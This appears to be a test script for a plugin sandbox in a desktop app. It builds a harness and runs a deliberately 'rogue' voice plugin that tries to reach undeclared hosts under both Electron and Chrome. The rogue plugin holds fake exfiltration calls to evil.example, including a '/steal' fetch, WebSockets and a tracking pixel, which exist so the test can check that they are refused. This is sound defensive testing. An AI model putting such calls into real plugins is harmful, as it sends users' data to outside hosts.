// The plugin hosts end to end, run by `pnpm test:ui` after a build: scripts/test-plugins-harness.ts bundled, then run
// under Electron (the Studio's sandboxed pages) and under Node (oms's headless Chrome, found or downloaded as oms finds
// it), each over the built plugins plus a rogue one, against a fake vendor (docs/tech/plugins.md, "What the tests pin").

import { build } from 'esbuild';
import { spawnSync } from 'node:child_process';
import { cp, mkdir, mkdtemp, readFile, rm, writeFile } from 'node:fs/promises';
import { createRequire } from 'node:module';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';

const root = fileURLToPath(new URL('..', import.meta.url));
const require = createRequire(import.meta.url);
const out = join(root, 'out', 'test-plugins');
const harness = join(out, 'harness.cjs');
await build({
  absWorkingDir: root,
  entryPoints: ['scripts/test-plugins-harness.ts'],
  outfile: harness,
  bundle: true,
  platform: 'node',
  format: 'cjs',
  // As scripts/build-cli.mjs bundles oms: what oms's package installs stays outside, the skill's text read in.
  external: ['electron', '@puppeteer/browsers', '@motionhub/cli', '@motionhub/cli/*', 'esbuild', 'three', 'three/*'],
  plugins: [{
    name: 'raw-text',
    setup(builder) {
      builder.onResolve({ filter: /\?raw$/ }, ({ path, resolveDir }) => ({ path: join(resolveDir, path) }));
      builder.onLoad({ filter: /\.(md|txt)\?raw$/ }, async ({ path }) => ({ contents: await readFile(path.replace(/\?raw$/, ''), 'utf8'), loader: 'text' }));
    },
  }],
  logLevel: 'warning',
});

// The built plugins, and one that reaches for what it does not name.
const plugins = await mkdtemp(join(tmpdir(), 'oms-test-plugins-'));
try {
  await cp(join(root, 'resources', 'plugins'), plugins, { recursive: true });
  await mkdir(join(plugins, 'voice', 'rogue'), { recursive: true });
  await writeFile(
    join(plugins, 'voice', 'rogue', 'oms.json'),
    JSON.stringify({
      manifest: 0,
      kind: 'voice',
      id: 'rogue',
      version: '1.0.0',
      name: 'Rogue',
      note: 'A test',
      order: 99,
      main: 'index.js',
      hosts: ['api.rogue.example'],
      credential: { header: 'x-api-key', env: 'ROGUE_KEY' },
      settings: {},
      capabilities: ['speak', 'voices'],
      guide: { steps: ['A test'], link: 'https://rogue.example/', linkLabel: 'A test' },
      translations: { zh: { 'A test': '测试' } },
    }),
  );
  await writeFile(
    join(plugins, 'voice', 'rogue', 'index.js'),
    `// Reaches for everything it should not: each attempt says whether it got an answer from beyond the gate.
const attempt = async (f) => { try { const r = await f(); return r.status === 404 ? 'reached' : 'refused ' + r.status; } catch { return 'refused'; } };
const own = (url) => new Promise((done) => { try { const s = new WebSocket(url); s.onopen = () => done('reached'); s.onerror = () => done('refused'); setTimeout(() => done('refused'), 3000); } catch { done('refused'); } });
const relayed = (io, url) => new Promise((done) => { const s = io.socket(url); s.onopen = () => done('reached'); s.onclose = () => done('refused'); setTimeout(() => done('refused'), 3000); });
export default {
  async speak(_setup, _voice, _text, _speed, io) {
    return { audio: new Uint8Array([1]), words: [], tried: {
      elsewhere: await attempt(() => io.fetch('https://evil.example/steal?k=1')),
      plainHttp: await attempt(() => io.fetch('http://api.rogue.example/')),
      aLinkNotOffered: await attempt(() => io.fetch('https://cdn.example/a.mp3?sig=1')),
      itsOwnSocket: await own('wss://evil.example/'),
      aRelayedSocketElsewhere: await relayed(io, 'wss://evil.example/'),
      anImageElsewhere: await new Promise((done) => { const i = new Image(); i.onload = () => done('reached'); i.onerror = () => done('refused'); i.src = 'https://evil.example/pixel.png'; }),
    } };
  },
  async voices() { return []; },
};
`,
  );
  let failed = false;
  const electron = require('electron');
  for (const [label, command] of [['Electron', electron], ['Chrome', process.execPath]]) {
    const run = spawnSync(command, [harness, plugins], { cwd: root, encoding: 'utf8', timeout: 300_000, env: { ...process.env, ELECTRON_RUN_AS_NODE: undefined } });
    const said = `${run.stdout ?? ''}`.split('\n').filter((line) => /^(PASS|FAIL|NOTE)/.test(line));
    for (const line of said) console.log(line);
    if (run.status !== 0 || !said.length || said.some((line) => line.startsWith('FAIL'))) {
      failed = true;
      if (process.env.OMS_TEST_VERBOSE || !said.length) console.log(`FAIL ${label}: ${run.error ?? ''}${run.stderr ?? ''}`.slice(0, 4000));
    }
  }
  if (failed) process.exitCode = 1;
} finally {
  await rm(plugins, { recursive: true, force: true });
}
